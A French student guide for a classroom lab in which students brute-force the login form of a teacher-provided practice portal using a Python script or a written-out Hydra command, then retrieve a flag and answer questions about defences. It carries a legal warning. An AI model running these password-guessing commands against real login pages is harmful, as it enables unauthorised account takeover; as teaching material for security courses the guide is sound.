# Guide élève — Bruteforce sur le portail Northwind OS

Cible autorisée : `http://IP_DU_SERVEUR:5000/` (ton prof te donne l'IP).

Tout ce qui suit n'est valable QUE contre ce serveur précis, dans ce
cadre de cours. Ne réutilise jamais ces techniques contre un autre
système sans autorisation écrite : c'est un délit (art. 323-1 du Code
pénal).

---

## Étape 1 — Reconnaissance

Ouvre la page dans ton navigateur, regarde le code source (`Ctrl+U`)
pour repérer le formulaire :

```bash
curl http://IP_DU_SERVEUR:5000/ | grep -A2 "input"
```

Note les noms des champs (`username`, `password`) et la méthode
(`POST`).

---

## Étape 2 — Préparer ton environnement d'attaque

Sur **ta propre machine** (pas sur le serveur) :

```bash
mkdir lab-attaque && cd lab-attaque
python3 -m venv venv
source venv/bin/activate
pip install requests
```

Récupère les fichiers `wordlist.txt` et `bruteforce.py` fournis par
ton prof, place-les dans ce dossier.

---

## Étape 3 — Option A : script Python (recommandé)

Ouvre `bruteforce.py`, change la ligne :

```python
TARGET_URL = "http://IP_DU_SERVEUR:5000/"
```

avec la vraie IP donnée par ton prof. Puis lance :

```bash
python3 bruteforce.py
```

Le script teste chaque mot de passe de `wordlist.txt` et t'affiche
celui qui fonctionne, avec le nombre de tentatives et le temps mis.

---

## Étape 3 — Option B : avec Hydra (outil de pentest standard)

Si Hydra est installé (`sudo apt install hydra` sur Kali/Debian) :

```bash
hydra -l admin -P wordlist.txt IP_DU_SERVEUR \
  http-post-form \
  "/:username=^USER^&password=^PASS^:Identifiants incorrects" \
  -t 4
```

- `-l admin` : nom d'utilisateur fixe à tester
- `-P wordlist.txt` : liste de mots de passe à essayer
- `-t 4` : 4 tentatives en parallèle

---

## Étape 4 — Vérifier que ça a marché

Une fois le mot de passe trouvé, connecte-toi manuellement sur
`http://IP_DU_SERVEUR:5000/` avec `admin` et le mot de passe trouvé.
Tu dois voir une page "ACCES ACCORDE" avec un flag du type :

```
FLAG{bruteforce_reussi_admin}
```

Envoie ce flag à ton prof pour valider l'exercice.

---

## Étape 5 — Et maintenant, pense défense

Réponds à ces questions (ton prof va te les demander) :

1. Combien de tentatives as-tu eu besoin de faire avant de trouver le
   bon mot de passe ?
2. Le serveur t'a-t-il bloqué, ralenti, ou demandé un captcha à un
   moment donné ? Pourquoi est-ce un problème ?
3. Si le mot de passe avait fait 16 caractères aléatoires au lieu
   d'être un mot du dictionnaire, ta wordlist aurait-elle fonctionné ?
4. Quelles protections empêcheraient ce type d'attaque ? (tu en
   testeras une version corrigée en classe)
